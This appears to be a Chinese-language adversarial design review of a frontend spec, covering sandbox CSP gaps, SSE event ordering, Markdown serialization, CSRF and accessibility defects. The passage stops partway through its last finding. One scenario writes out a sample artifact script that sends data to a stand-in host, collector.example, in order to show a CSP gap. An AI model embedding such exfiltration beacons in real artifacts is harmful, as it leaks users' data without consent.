# 独立对抗评审报告：`06-frontend-technical-spec.md`（前端技术方案设计）

| 评审属性 | 说明 |
| :--- | :--- |
| **被审文档** | `docs/design/06-frontend-technical-spec.md`（`DESIGN-06`，911 行） |
| **评审角色** | 独立领域主审（红蓝对抗 / 蓝方证伪视角） |
| **核查基线** | `PRD-00`–`PRD-06`（核准需求基线）、`DESIGN.md`、`DESIGN-01`（系统架构）、`DESIGN-02`（UI/UX 与交互）、`DESIGN-03`（布局规范）、`DESIGN-04`（动效规范）、`DESIGN-05`（后端技术方案）、收敛视觉原型基线（`v3-app.css`、`budde-workspace-v3.html`） |
| **公开开源纯净度核查** | **通过（已核实）**：全文未发现私有环境标识、个人域名、专有外部笔记格式或特定托管平台耦合，严格符合左移分层（Shift Left `L0–L2`）要求 |
| **最终裁决（Verdict）** | **`CHANGES_REQUESTED`（需修订后复审）** |

---

## 1. 总体结论与严重级别统计

### 1.1 总体评价

`DESIGN-06` 完成了 React 19 + TypeScript + Tiptap + CodeMirror 6 + TanStack Query/Virtual + Zustand 的总体前端选型与目录分层（`app -> features -> shared`），在虚拟化递归树、三模式编辑器、Web Worker 行级差异（Diff）计算、代码拆分与自动化验证矩阵方面具备较完整的工程骨架，且保持了 `L0–L2` 开源纯净度。

但在与核准需求基线（`PRD-00`–`PRD-06`）及相邻设计规范（`DESIGN.md`、`DESIGN-01`–`DESIGN-05`）交叉核验及蓝方证伪（Blue-Team Falsification）后，发现若干**高危阻塞项**与**跨文档契约断裂**，主要集中在四个方面：

1. **交互式 HTML 产物（HTML Artifact）沙箱隔离缺口与跨拓扑兼容性冲突**：轨道 B 使用 `<iframe srcDoc>` 时缺失内容安全策略（Content-Security-Policy, CSP）下发闭环且 `sanitizedSingleHtml` 语义自相矛盾；同时 `sandboxOriginGuard` 对非泛域名并列沙箱源（`DESIGN-01`/`DESIGN-05` 的 `Profile B/C` 方案）误剥离 `allow-same-origin`，导致多文件产物不可用。
2. **服务器推送事件（Server-Sent Events, SSE）单调游标归约器与 PostgreSQL 并发乱序提交不兼容**：后端采用 `BIGSERIAL` 生成 `event_seq`，并发事务提交天然乱序，前端以 `evt.event_seq <= lastEventSeq` 一律丢弃会导致关键安全/状态事件永久丢失；叠加多标签页回声过滤顺序未闭合与输入法组合态（Input Method Editor Composition, IME Composition）上屏转脏分支缺口。
3. **脏块序列化与大文档虚拟化存在隐蔽数据损坏与不可实现假设**：按顶级块索引追踪脏区在块插入/删除/回车分裂（`splitBlock` 复制节点属性）时发生错位；在可编辑区域（`contenteditable`）的 ProseMirror 上宣称启用“块级视口虚拟化”会直接破坏浏览器原生选区与坐标映射。
4. **前后端接口契约与相邻 UI/布局/动效规范多处错位**：缺失后端强制要求的跨站请求伪造（Cross-Site Request Forgery, CSRF）请求头 `X-Budde-CSRF`；DTO 字段与后端数据定义语言（Data Definition Language, DDL）及规范错误码集合不闭合；减弱动态效果策略（`0.01ms`）直接违背 `DESIGN-04 §6.1` 明令禁止项；`Dialog.tsx` 存在必败的网页无障碍富互联网应用（Accessible Rich Internet Applications, ARIA）悬空引用缺陷。

### 1.2 严重级别统计

| 严重级别 | 数量 | 判定口径与合入影响 |
| :--- | :---: | :--- |
| **高（High — 合入阻塞）** | **4** | 安全隔离缺口、并发状态丢失、无损编辑数据损坏与前后端契约断裂，**必须全部修复后方可进入研发** |
| **中（Medium — 需修复）** | **5** | 与 `DESIGN.md` / `DESIGN-02` / `DESIGN-03` / `DESIGN-04` 规范冲突、无障碍门禁必败、缓存隐私竞态与状态边界模糊 |
| **低（Low — 建议优化）** | **3** | 错误码别名映射表缺失、首屏体积预算细化与术语一致性微调 |

### 1.3 事实状态分层声明

- **已核实**：本文所有行号引用、DDL 字段比对、错误码枚举比对、CSS 令牌与规则冲突、源码示例逻辑缺陷均通过直接逐行阅读 `DESIGN-06`、`DESIGN.md`、`DESIGN-01`–`DESIGN-05`、`PRD-00`–`PRD-06` 及收敛原型基线完成核验。
- **推断**：`chunk-core <= 180 KiB (Gzipped)` 在未按需拆分 Radix 原语与 `idb` 时的体积逼近风险，系基于同类 React 19 + TanStack Query + Zustand + Radix 依赖树规模的工程经验推断。
- **待验证与验证局限**：本次为设计阶段静态文档独立评审，尚未存在可执行的 `web/` 源码与浏览器运行时；修复落地后需通过 Vitest、`fast-check`、Playwright 与 `@axe-core/playwright` 实测验证。

---

## 2. 蓝方证伪场景（Blue-Team Adversarial Falsification Scenarios）

### 场景 1：HTML 产物轨道 B `srcDoc` CSP 失守 + 非泛域名 `Profile B/C` 多文件产物全量瘫痪

- **攻击/失效前置条件**：
  - 子场景 1A：用户在本地单端口 `Profile A`（轨道 B）打开一篇单文件交互式 HTML 产物，文档内嵌脚本执行 `fetch("https://collector.example/leak?d=" + payload)` 或 `new Image().src = "https://collector.example/px"`。
  - 子场景 1B：运维按 `DESIGN-01 §3.1` 与 `DESIGN-05 §6.2` 的推荐拓扑部署 `Profile B/C`，配置并列无父子域关系的独立沙箱源 `https://sandbox.example.com`（非泛域名 `ephemeral_subdomain`），并在工作区打开多文件 HTML 产物（内含 `fetch("./data.json")` 与 ES Modules）。
- **按现行 `DESIGN-06` §4.1（L684–L700）执行路径**：
  - 在 1A 中，前端采用 `<iframe srcDoc={sanitizedSingleHtml} sandbox="allow-scripts allow-downloads">`。由于 `srcDoc` 不经独立 HTTP 响应承载，后端在沙箱端点下发的 `Content-Security-Policy: default-src 'none'; connect-src 'none'; form-action 'none'` 响应头**完全不会生效**；若 `srcDoc` 内部未由服务端/前端注入受控 `<meta http-equiv="Content-Security-Policy">`，产物直接继承主工作区宽松 CSP，恶意脚本可绕过离线限制外传数据。另一方面，若按变量名 `sanitizedSingleHtml` 对产物运行 `DOMPurify`，则会剥离合法 `<script>` 导致全部交互产物白屏失效；若未做清洗，命名会误导后续实现者。同时，`POST /api/v1/nodes/{id}/artifact-session`（`PRD-02 §7.3`）仅返回 `entry_url`，并不返回 HTML 源码正文。
  - 在 1B 中，`sandboxOriginGuard.ts` 执行红线判断 `isolation_track !== 'ephemeral_subdomain'` 即强制剥离 `allow-same-origin`，使多文件静态包落入不透明 `null` 源，导致所有相对路径 `fetch('./data.json')`、ES Modules 导入与 `.wasm` 加载 100% 触发跨源（CORS）阻断，功能完全瘫痪；同时拦截 `allow-forms` 也与 `DESIGN-01 §4.4` / `PRD-00 §4.4` 的沙箱白名单直接冲突。
- **证伪结论**：§4.1 同时存在**安全防线缺口**与**跨架构文档部署兼容性断裂**，无法直接落地。

### 场景 2：PostgreSQL 并发乱序提交导致 SSE 永久丢事件 + IME 选词上屏状态丢失

- **触发前置条件**：
  1. 后端按 `DESIGN-05 §2.2 & §4.2` 使用 `BIGSERIAL` 为 `realtime_events.event_seq` 分配序号，并在事务提交时发送 `pg_notify('budde_realtime', event_seq::text)`。
  2. 时刻 `T0`：长事务 `TxA`（如跨空间移动或收紧空间出站策略 `space.egress_policy_changed`）先分配 `event_seq = 100`。
  3. 时刻 `T1`：短事务 `TxB`（如另一节点自动保存 `node.revision_committed`）分配 `event_seq = 101` 并率先提交，触发 `pg_notify(101)`。
  4. 时刻 `T2`：`TxA` 提交并触发 `pg_notify(100)`。
  5. 叠加分支：同一浏览器打开 Tab A（Web Locks Leader）与 Tab B（Follower），Tab B 处于洁净文档中文输入法组合态（`isDirty = false, isComposing = true`），期间收到远端 `revision = R+1`，随后用户敲空格选词上屏。
- **按现行 `DESIGN-06` §2.5（L473–L524）与 §3.5（L605–L607）执行路径**：
  - 前端先收到 `event_seq = 101`，执行 `ctx.setLastEventSeq(101)`。
  - 数毫秒后收到 `event_seq = 100`，命中第 496 行 `if (evt.event_seq <= ctx.getLastEventSeq()) return;`，**`space.egress_policy_changed`（`seq=100`）被永久静默丢弃**！工作区 UI 继续保持“可公开分享”旧状态，且除全量刷新外永不自愈。
  - 若 Leader Tab A 收到由自身发起的写事件（`origin_client_id === A`），先执行第 499 行回声过滤再决定是否通过 `BroadcastChannel` 扇出，则同浏览器中打开同一文档的 Tab B 彻底漏接更新。
  - 在 IME 分支中，`applyRealtimeEventWithGuard` 在 `isComposing === true` 时挂起刷新 `deferRemoteReload(R+1)`；用户选词上屏后状态从 `Composing` 迁入 `Dirty`（§3.5 状态图仅在 `Composing -> Clean` 触发挂起刷新），却未规定在 `Composing -> Dirty` 时消费挂起版本号立即转入 `Conflict` 态——导致编辑器滞留在过期修订上继续编辑，或若实现者在 `compositionend` 无条件执行挂起重载，将直接抹掉用户刚上屏的中文文本。
- **证伪结论**：§2.5.2 的单调游标过滤在 PostgreSQL 并发事务模型下数学上不成立，且未闭合多标签扇出与 IME 竞态。

### 场景 3：脏块索引漂移 + `splitBlock` 属性克隆破坏无损 Markdown 往返，叠加 `contenteditable` 虚拟化崩坏选区

- **触发前置条件**：
  1. 用户在 `Edit` 模式打开一篇包含 20 个顶级块、自定义表格对齐空格、未改动的引用式链接定义与水平分隔线 `---` 的规范 `LF` Markdown 文档。
  2. 用户在块 `#2` 末尾按 `Enter` 回车拆分为两段（或在块 `#1` 与 `#3` 之间删除空段落，使块 `#1` 正文紧贴原块 `#3` 的 `---`）。
  3. 另一场景：用户强制将一篇 `3,000` 块的长文档切入 `Edit` 模式并执行全选复制（`⌘A`）或跨屏拖拽选区。
- **按现行 `DESIGN-06` §3.3（L560–L574）与 §3.4（L583）执行路径**：
  - `DirtyBlockTrackerPlugin` 以顶级块索引集合 `dirtyTopIndices` 追踪脏块并回放未触及块的 `rawSlice`：一旦插入或删除顶级块，后续块索引全部偏移，索引映射彻底错位；即便将 `blockId` 写入 ProseMirror 节点 `attrs`，ProseMirror 默认 `splitBlock` 命令会将源节点的 `attrs` 原样复制到拆分出的新兄弟节点，导致两个独立块共享同一 `blockId`，在合并阶段引发切片重复覆盖或新段丢失。
  - 当删除普通段落与 `---` 分隔线之间的中间块后，直接按原始 `rawSlice` 拼接且未校验相邻块分隔空行，会使 `段落文本\n---` 在下次解析时静默畸变为二级 Setext 标题（`<h2>`），破坏文档结构语义。
  - 对 `3,000` 块大文档在 ProseMirror `contenteditable` 内部做 DOM 移除式“块级视口虚拟化”，会导致视口外节点从 DOM 树消失，进而破坏浏览器原生跨屏选区、`⌘A`、页面查找及 ProseMirror `posAtCoords` / `domAtPos` 映射。
- **证伪结论**：§3.3 的索引脏块追踪与 §3.4 的富文本虚拟化方案在边界编辑操作下必然触发静默数据损坏或编辑器运行时崩溃。

### 场景 4：空间收紧为 `strict_private` 后的 SW 隐私缓存滞留 + `Dialog.tsx` 悬空 `aria-labelledby` 导致 CI 必败

- **触发前置条件**：
  1. 用户先在 `standard` 空间浏览含多张敏感设计图的文档，Service Worker（SW）按 `CacheFirst` 将 `/api/v1/spaces/{space_id}/media/*` 写入浏览器 Cache Storage；随后用户将该空间收紧为 `strict_private` 并开启 `disable_offline_local_drafts = true`（或触发会话失效 `HTTP 401` 登出，同时后台仍有 1 条媒体拉取请求在途）。
  2. 任意 Playwright + `@axe-core/playwright` 门禁测试打开命令面板（`⌘K`）或确认弹窗。
- **按现行 `DESIGN-06` §5.1.1–§5.1.2（L803–L817）与 §1.4（L172、L215–L216）执行路径**：
  - SW 线程与前端 TanStack Query 内存隔离，无法同步读取 `activeSpacePolicy`；空间切换为 `strict_private` 时规范未定义清除既有空间媒体缓存桶的指令，私密图片永久滞留磁盘；登出/`401` 清理缓存时未先中止在途请求或校验清理代际号，在途响应返回后仍会将图片重新写入已删除的 Cache Storage。
  - `Dialog.tsx` 声明 `const titleId = useId()` 并直接写入 `<dialog aria-label={ariaLabel} aria-labelledby={titleId}>`，但从未把 `titleId` 暴露给任何子标题元素，导致 DOM 中不存在对应 `id`。依据 WAI-ARIA 规范，`aria-labelledby` 优先级高于 `aria-label`，且指向不存在 ID 会直接触发 `axe-core` 的 `aria-valid-attr-value` 严重违规，使 §5.4 宣称的“0 个 Critical / Serious 违规”门禁 100% 失败。
- **证伪结论**：缓存安全清理闭环存在竞态漏洞，且共享基础原语 `Dialog.tsx` 自身违反无障碍校验门禁。

---

## 3. 问题清单（按严重级别分级）

### 高严重级别（High — 合入阻塞条件）

#### [H-01] HTML 产物轨道 B `srcDoc` 缺少 CSP 隔离且 `sandboxOriginGuard` 与非泛域名并列沙箱拓扑冲突
- **章节定位**：`06-frontend-technical-spec.md` §4.1（L684–L700）
- **触发条件与后果**：
  1. 轨道 B 使用 `srcDoc={sanitizedSingleHtml}` 时脱离 HTTP 响应头链路，缺失服务端下发的 `strict_offline` CSP（`connect-src 'none'; form-action 'none'`）与 `Referrer-Policy`，使不可信脚本在 `sandbox="allow-scripts allow-downloads"` 下可绕过离线约束外联；同时 `sanitizedSingleHtml` 命名易误导实现者使用 `DOMPurify` 剥离合法 `<script>`，且 `POST /api/v1/nodes/{id}/artifact-session`（`PRD-02 §7.3`）并不返回 HTML 源码。
  2. 第 687–688 行在 `isolation_track !== 'ephemeral_subdomain'` 时一律强制剥离 `allow-same-origin` 并拒绝 `allow-forms`，与 `DESIGN-01 §3.1/§4.4` 及 `DESIGN-05 §4.4/§6.2` 的 `Profile B/C` 独立并列无 Cookie 沙箱域（`https://sandbox.example.com`）产生直接冲突，导致非泛域名生产部署下所有多文件静态包（相对 `fetch()` / ES Modules）全量不可用。
- **最小根因修复**：
  1. 明确轨道 B（单端口降级）优先加载服务端返回的同域 `session.entry_url`（携带完整 HTTP `Content-Security-Policy` 与 `Cache-Control: no-store` 响应头，且强制 `sandbox="allow-scripts allow-downloads"` 绝不附带 `allow-same-origin`）；若确需走 `srcDoc`（仅限单文件无独立路径预览场景），须由后端在明确的新字段中返回**已注入受控 `<meta http-equiv="Content-Security-Policy" content="...">` 与 `<meta name="referrer" content="no-referrer">` 的原始受管单文件 HTML**（重命名为 `cspWrappedSingleHtml`，严禁对其执行剥离脚本的 HTML 清洗）。
  2. 将 `sandboxOriginGuard.ts` 与 `DESIGN-01`/`DESIGN-05`/`PRD-02` 收敛统一：允许在独立无 Cookie 沙箱源（`ephemeral_subdomain` 泛域名临时子域，或经启动期父子域隔离自检的独立并列无 Cookie 域 `dedicated_sandbox_origin`）的多文件包放行 `allow-same-origin`，但严格守住红线——只要 `sandboxOrigin === window.location.origin` 或为分享网关同源、或为单文件/不透明轨道，一律强制剥离 `allow-same-origin`；同时明确统一 `allow-forms` 裁决（与 `PRD-02 SEC-02` 保持禁用并在 `DESIGN-01`/`PRD-00` 同步对齐，或明确标注与后端白名单一致）。

#### [H-02] SSE 单调 `event_seq` 过滤在 PostgreSQL 并发提交下永久丢事件，且缺失全事件归约与 IME 上屏冲突闭环
- **章节定位**：`06-frontend-technical-spec.md` §2.5.1–§2.5.2（L470–L524）、§3.5（L602–L616）
- **触发条件与后果**：
  1. 后端 `realtime_events.event_seq` 为 PostgreSQL `BIGSERIAL`（`DESIGN-05 §2.2`），多事务并发提交时大序号可先于小序号可见。第 496 行 `if (evt.event_seq <= ctx.getLastEventSeq()) return;` 会永久丢弃后提交的小序号事件（含 `space.egress_policy_changed`、`node.trashed`、`agent.proposal_created` 等高敏状态变更）。
  2. Web Locks Leader 收到本端事件（`origin_client_id === leaderClientId`）若在广播前过滤回声，将导致同浏览器打开同一文档的 Follower 标签页停留在陈旧修订。
  3. `applyRealtimeEventWithGuard` 仅处理 `node.revision_committed`，未定义其余 20 类事件的 Query 缓存更新/失效策略与已打开标签状态联动（如被他端删除/永久清除时标签转只读横幅、策略收紧时立即刷新分享锁态与清理 SW 媒体缓存）。
  4. §3.5 状态机遗漏 `Composing -> Dirty` 路径对 `deferredRemoteReload` 的处置：用户中文选词上屏使文档变脏时，未能即时转为 `Conflict` 态，或误触发重载覆盖刚输入的文本。
- **最小根因修复**：
  1. 用**有界已见集合 + 连续低水位游标（Contiguous Low-Water Mark）**替代单一 `<= lastEventSeq` 丢弃：维护 `contiguousSeq`（作为断线重连 `Last-Event-ID`）与有界去重集 `seenEventIds`（如最近 `2,048` 条 `event_id`），允许小窗口内乱序到达的 `event_seq` 正常应用并推进低水位；单节点更新仍由 `revision_number <= cached.current_revision` 兜底保单调性。
  2. 明确 Leader 收到 SSE 事件后**先无条件经 `BroadcastChannel` 扇出原始信封**，再由各标签页各自比对 `evt.origin_client_id === selfTabClientId` 决定是否跳过本端正文重载。
  3. 补齐其余核心事件类别（`space.*`、`node.moved/trashed/purged`、`tree.rebalanced`、`agent.*`、`egress.*`、`publication.*`、`sync.full_resync_required`）的归约路由表。
  4. 在 §3.5 状态机补充明确规则：`compositionend` 触发后若检测到文本变更（`Composing -> Dirty`）且存在 `pendingRemoteRevision > localBaseRevision`，立即清空挂起重载并转入 `Conflict` 态（暂停自动保存、固化草稿至 IndexedDB、弹出冲突横幅）。

#### [H-03] 脏块序列化器索引漂移与块分裂隐患，以及 ProseMirror 块级虚拟化不可实现假设
- **章节定位**：`06-frontend-technical-spec.md` §3.3（L560–L574）、§3.4（L583）
- **触发条件与后果**：
  1. 以 `dirtyTopIndices` 追踪脏块在块增删/拖拽重排后索引整体错位；ProseMirror 原生回车分块（`splitBlock`）会克隆节点 `attrs`，导致两块共享同一 `blockId`，破坏切片唯一性并造成局部序列化数据错乱或重复。
  2. 拼接未改动 `rawSlice` 时未对边界分隔空行与语法耦合（如普通段落后紧跟 `---` 变为 Setext 标题、相邻异符列表拼接）做保护性规范化，且未说明 `prosemirror-history` 撤销回到未改动态时的脏块回滚语义。
  3. §3.4 对强制切入 `Edit` 的超大文档要求“开启块级视口虚拟化”，在 `contenteditable` 容器中动态卸载视口外 DOM 会破坏浏览器原生全选、查找、IME 与 ProseMirror 坐标映射。
- **最小根因修复**：
  1. 废弃“索引追踪”表述，改为**基于事务步映射（`tr.mapping`）+ 唯一不可复制 `originBlockId`**：通过自定义 ProseMirror `appendTransaction` 钩子确保任意分裂/粘贴产生的新块自动清空 `originBlockId`（标记为新建脏块），未修改且唯一保留 `originBlockId` 的顶级块才允许回放 `rawSlice`；同时将脏区标记存储在不可变插件状态中或按内容哈希（`rawHash`）判定，兼容 Undo/Redo 精确还原。
  2. 在 `dirtyBlockSerializer.ts` 中增加**块间安全边界校验器**：当两相邻块中至少一方被修改或原中间块被删除时，检查衔接边界是否会触发 Setext 标题、列表合并或缩进代码块误判，必要时自动补齐规范空行分隔。
  3. 将 §3.4 大文档强制切入 `Edit` 时的渲染优化更正为工程可行方案：顶级块采用 CSS `content-visibility: auto; contain-intrinsic-size: auto 48px` 跳过视口外布局与绘制（不移除 DOM，完整保留选区与坐标映射），配合 `IntersectionObserver` 懒渲染重型 NodeView（Mermaid / KaTeX / HTML 产物卡片）。

#### [H-04] `shared/api/` 缺失 `X-Budde-CSRF` 双重防线且 DTO / 错误码 / 信封契约与后端 `DESIGN-05` / `DESIGN-01` 断裂
- **章节定位**：`06-frontend-technical-spec.md` §1.2（L88）、§1.5（L240–L342）、§2.2.2（L416）、§5.1.2（L814）
- **触发条件与后果**：
  1. `DESIGN-01 §4.1` 要求所有浏览器非安全方法（`POST`/`PUT`/`PATCH`/`DELETE`）同时通过 `Origin` 与 `X-Budde-CSRF` 自定义头校验，且支持 TOTP 多因素认证（Multi-Factor Authentication, MFA）半认证流转；`DESIGN-06` 的 `client.ts` 未包含 `X-Budde-CSRF` 获取/注入与 MFA 挑战路由，写请求将全量失败。
  2. 字段与类型契约不对齐导致编译或运行时缺陷：
     - `TreeNodeSummary` 声明必填 `presentation_mode`，但后端 `DESIGN-05 §2.2` `nodes` 表无此列（仅 `node_lifecycles.entry_presentation`）；
     - `NodeLifecycleProjection` 遗漏 `priority`、`due_date`、`previous_status`、`previous_stage_id`（`DESIGN-05 §2.2`、`PRD-03 §2.2.1`、`DESIGN-02 §6.1` 均要求）；
     - `SpaceSummary` 遗漏 `lifecycle_config_version`（`DESIGN-05 §3.4` 阶段/类型删除 OCC 必填），且 `policy_version` 嵌套在 `egress_policy` 内与后端顶层列位置不一致；
     - `SpaceEgressPolicy` 遗漏 `disable_offline_local_drafts?: boolean` 与 `mcp_draft_requires_approval?: boolean`，导致 §5.1.2 逻辑在 `strict: true` 下无法编译。
  3. `CanonicalErrorCode` 缺失后端关键错误码（`ERR_MIGRATION_REQUIRED`、`ERR_POLICY_VERSION_CONFLICT`、`ERR_ACTIVE_PUBLICATIONS_EXIST`、`ERR_NOT_FOUND`、`ERR_TARGET_NOT_FOUND`、`ERR_AMBIGUOUS_TARGET`、`ERR_INVALID_LIFECYCLE_TRANSITION`、`ERR_LAST_STAGE_CANNOT_DELETE`、`ERR_ROLLBACK_CONFLICT`、`ERR_BATCH_UNDO_EXPIRED`、`ERR_EXPORT_CONCURRENCY_LIMIT`、`ERR_ARTIFACT_DISALLOWED_FILE_TYPE`、`ERR_SYNC_ENDPOINT_FORBIDDEN`、`ERR_IMPORT_DRY_RUN_REQUIRED`），并将 `ERR_MIGRATION_REQUIRED` 误写为 `ERR_LIFECYCLE_MIGRATION_REQUIRED`；`ApiErrorEnvelope` 也未说明从后端嵌套体 `{ error: { code, message, details }, request_id }` 解包的转换逻辑。
- **最小根因修复**：
  1. 在 `shared/api/client.ts` 明确 `credentials: 'same-origin'`、`X-Budde-Client-Id` 与 `X-Budde-CSRF`（从登录/会话启动接口或非 HttpOnly 元信息获取并在会话轮换后刷新）的统一注入契约，并补充登录与 MFA 挑战页路由。
  2. 将 `shared/api/types.ts` 与 `DESIGN-05 §2.2` 逐字段对齐：移除 `TreeNodeSummary.presentation_mode`（收口至 `lifecycle?.entry_presentation`）；补齐 `NodeLifecycleProjection` 与 `SpaceSummary`/`SpaceEgressPolicy` 缺失字段并明确 `policy_version` 权威挂载位置。
  3. 完整对齐 `CanonicalErrorCode` 联合类型与后端 `DESIGN-05 §4.1` 错误码字典，并明确 `parseApiError()` 对 `{ error: { code, message, details }, request_id }` 及旧别名码的统一解包归一化规则。

---

### 中严重级别（Medium — 需修复）

#### [M-01] 布局外框、减弱动效、树缩进封顶、右侧面板与响应式断点同 `DESIGN.md` / `DESIGN-03` / `DESIGN-04` 存在多处冲突
- **章节定位**：`06-frontend-technical-spec.md` §1.2（L69–L70）、§1.3（L111–L139）、§2.3（L426）、§2.4（L464）、§5.1.3（L819–L824）、§5.3（L898）
- **触发条件与后果**：
  1. **违背 `DESIGN-04 §6.1` 动效红线**：§5.3 要求 `@media (prefers-reduced-motion: reduce)` 将过渡压缩至 `0.01ms`，而 `DESIGN-04 §6.1` 明令禁止全局 `0.01ms` 一刀切（会破坏 `getAnimations()` 退场与深链接 `1200ms` 单次收敛提示，要求空间位移由 `no-preference` 包裹、非空间态保留 `--dur-reduced-fade: 100ms`）。
  2. **违背 `DESIGN-03 §1.1` & `DESIGN.md §7` 固定 Chrome `<= 104px` 红线**：将 `--h-lifecycle-bar: 34px` 列入 `layout.css` 固定几何令牌，易被误实现为第二层常驻固定顶栏，破坏 `40 + 38 + 26 = 104px` 外框预算（正确做法为 `38px` 顶栏内嵌 `24px` 胶囊 + 可滚动文档头内联 `.doc-props-bar`）。
  3. **递归树缩进 Off-by-One**：§2.3 `visualDepth: Math.min(depth, 6)` 对 0-based 深度会缩进至第 7 层（`84px`），比 `DESIGN-03 §4.1`（`MAX_VISUAL_DEPTH = 5`，第 6 层封顶 `70px`）多占 `14px` 标题净宽。
  4. **右侧面板与中屏断点遗漏**：§2.4 将右侧面板宽度写死为 `288px` 且 `rightPanel` 枚举遗漏 `'lifecycle'`（`DESIGN-03 §2.4` 为可调 `260–420px` + `clampDockedPaneWidth` 保 `center-stage >= 420px`，`DESIGN-02 §1.1` 含 `'lifecycle'`）；§5.1.3 漏掉 `1024–1279px`（右侧覆层抽屉）与 `769–1023px`（双侧互斥覆层抽屉）断点；§1.3 漏掉 `DESIGN.md` 的 `--text-3-aa` 与 8 组受控 `--tag-*-*` 语义令牌且 CSS 几何变量名与 `DESIGN.md`/`DESIGN-03` 不统一。
- **最小根因修复**：
  1. 删除 §5.3 中 `0.01ms` 压缩规则，严格引用 `DESIGN-04 §3 & §6` 的双媒体查询策略（`no-preference` 控制空间位移，`reduce` 保留 `100ms` 非空间透明度反馈，并明确桌面停靠面板外框 `0ms` 落位 + 内层合成显影，禁用 `width` 过渡）。
  2. 移除固定 `--h-lifecycle-bar: 34px` 顶栏声明，明确生命周期属性在文档内采用 `38px` 顶栏单胶囊 + 可滚动 `<header class="doc-header">` 内联属性条。
  3. 将 `visualDepth` 修正为 `Math.min(relativeDepth, 5)`（0-based，1-based 第 6 层封顶 `70px`）；补齐右侧面板 `260–420px` 宽度持久化、`clampDockedPaneWidth`、`'lifecycle'` 页签、`1024–1279px` / `769–1023px` 两档断点，并将 `semantic.css` / `layout.css` 令牌名与 `DESIGN.md §2.1` 完全对齐（含 `--text-3-aa` 与 `--tag-*-*`）。

#### [M-02] `Dialog.tsx` 存在必败的悬空 `aria-labelledby` 缺陷，且未对齐 `DESIGN-04` 顶层退场与 `DESIGN-02` `Esc` 分层栈
- **章节定位**：`06-frontend-technical-spec.md` §1.4（L146–L224）、§5.3（L890）
- **触发条件与后果**：
  1. `Dialog.tsx` 写入 `aria-labelledby={titleId}` 却未将 `titleId` 绑定至任何子标题元素，DOM 中缺失对应 ID，导致屏幕阅读器命名解析异常且必然触发 `axe-core` `aria-valid-attr-value` 门禁失败。
  2. 未区分 `cmd-dialog`（`0ms` 瞬时响应）与 `modal-dialog`（`200ms` `@starting-style` + `closeModalDialog` `data-closing` 跨浏览器退场），且 `Safari` 降级监听器直接绑定 `pointerdown` 未排除点击对话框滚动条误关场景。
  3. 缺失与 `DESIGN-02 §8.2` 6 层 `Esc` 栈的协同协议：当 `<dialog closedby="any">` 内部打开 Radix/自定义下拉菜单时，按 `Esc` 易穿透同时关闭下拉与外层弹窗。
- **最小根因修复**：
  1. 修正 `Dialog.tsx` 无障碍属性：当提供 `title` 渲染内置 `<h2 id={titleId}>` 时才绑定 `aria-labelledby={titleId}`，否则仅保留 `aria-label={ariaLabel}`（绝不输出悬空 ID）。
  2. 引入 `variant: 'command' | 'modal'` 严格区分 `0ms` 与 `200ms` 退场（接入 `DESIGN-04 §5.3` `closeModalDialog` 探针降级）；在 `cancel` 事件中校验当前 `EscapeStack` 顶层是否被内层浮层占据（占据时 `e.preventDefault()` 仅消解最顶层浮层）。

#### [M-03] Service Worker 媒体 `CacheFirst` 策略在空间收紧 `strict_private` 与 `401` 登出时存在隐私缓存残留竞态
- **章节定位**：`06-frontend-technical-spec.md` §5.1.1–§5.1.2（L803–L817）
- **触发条件与后果**：
  1. SW 运行在独立 Worker 线程，无法同步访问 TanStack Query 中的 `activeSpacePolicy`；规范未说明 SW 如何获知某空间开启禁本地缓存，也未定义空间从 `standard` 收紧至 `strict_private`（收到 `space.egress_policy_changed`）时主动清空既有 `budde-media-{space_id}` 缓存桶。
  2. 登出或收到 `401` 执行 `caches.delete()` 清理期间，若有在途媒体 `fetch` 响应稍后返回，Workbox `CacheFirst` 仍可能把敏感媒体重新写回 Cache Storage，违背零残留清除契约。
- **最小根因修复**：
  1. 明确服务端在 `strict_private` 且开启禁缓存空间对媒体端点下发 `Cache-Control: no-store, private, max-age=0`，SW 仅允许缓存响应头不含 `no-store` 的 `200 OK` 媒体；同时前端收到 `space.egress_policy_changed`（策略收紧）时向 SW 发送 `PURGE_SPACE_CACHE(spaceId)` 清除该空间旧缓存桶。
  2. 登出/`401` 清理流程增加单调递增 `authEpoch` 守卫：SW 在将任意响应写入缓存前校验请求发起时的 `authEpoch === currentAuthEpoch`，避免在途请求回填已清空的缓存。

#### [M-04] HTML 产物卡片高度上限前后冲突（`1600px` vs `4000px`），且 `postMessage` 调高与文档脏状态边界未隔离
- **章节定位**：`06-frontend-technical-spec.md` §3.2（L554）、§4.2（L715–L758）
- **触发条件与后果**：
  1. §3.2 规定底边拖拽调高范围为 `180px–1600px`，而 §4.2 `ARTIFACT_HEIGHT_MAX` 却定义为 `4000`，同一组件存在两套上限。
  2. 未界定产物通过 `budde:artifact:resize` 上报高度时的归属语义：若将产物主动发出的 `resize` 直接写回 Markdown 嵌入参数 `![[ULID|height=...]]`，则**仅打开文档阅读即会被产物脚本置脏并触发自动保存生成冗余修订**，直接破坏 `PRD-02 AC-01` 无编辑零脏态不变量。
  3. 仅定义了主题变化时的 `postThemeSyncToArtifact`，未约定 `iframe` 首次 `onLoad` 与重载完成后主动补发当前主题。
- **最小根因修复**：
  1. 统一两种高度场景语义：内联卡片用户手动拖拽高度上限锁定 `180px–1600px`（仅用户显式松手后通过单条可撤销事务写回 Markdown `height=` 参数）；产物自主上报的 `budde:artifact:resize` 仅调整当前会话运行时渲染高度（内联卡片同样钳位至 `1600px`，独立全画布视图可放宽至 `4000px`），**绝不修改 Markdown 正文、绝不置脏**。
  2. 在 `ArtifactSandboxFrame` 的 `onLoad` 钩子中显式调用一次 `postThemeSyncToArtifact`。

#### [M-05] `OpenTab` 视图模式未按 `nodeKind` 判别约束且缺失审阅深链接状态，`Split` 模式滚动权切换契约缺失
- **章节定位**：`06-frontend-technical-spec.md` §2.4（L441–L454）、§3.4（L584–L589）
- **触发条件与后果**：
  1. `OpenTab` 将 `viewMode` 声明为扁平联合 `'edit' | 'split' | 'source' | 'preview'`，无法在编译期阻止非法状态组合（如 `html_artifact` 切入 `'edit'`），且遗漏 `DESIGN-02 §1.1` 定义的 `diffContext` 与 `proposalId`，导致多标签切换时无法保持某标签正在审阅的 Diff/提案上下文。
  2. §3.4 未承接 `DESIGN-03 §3.2` 的 `Split` 滚动所有权切换契约（`@container stage (inline-size >= 820px)` 时 `.workspace-main` 置 `overflow: hidden` 将纵向滚动下放至左右双栏；`< 820px` 退化为单列堆叠并归还滚动给 `.workspace-main`），易在 `Split` 模式下产生嵌套双滚动条。
- **最小根因修复**：
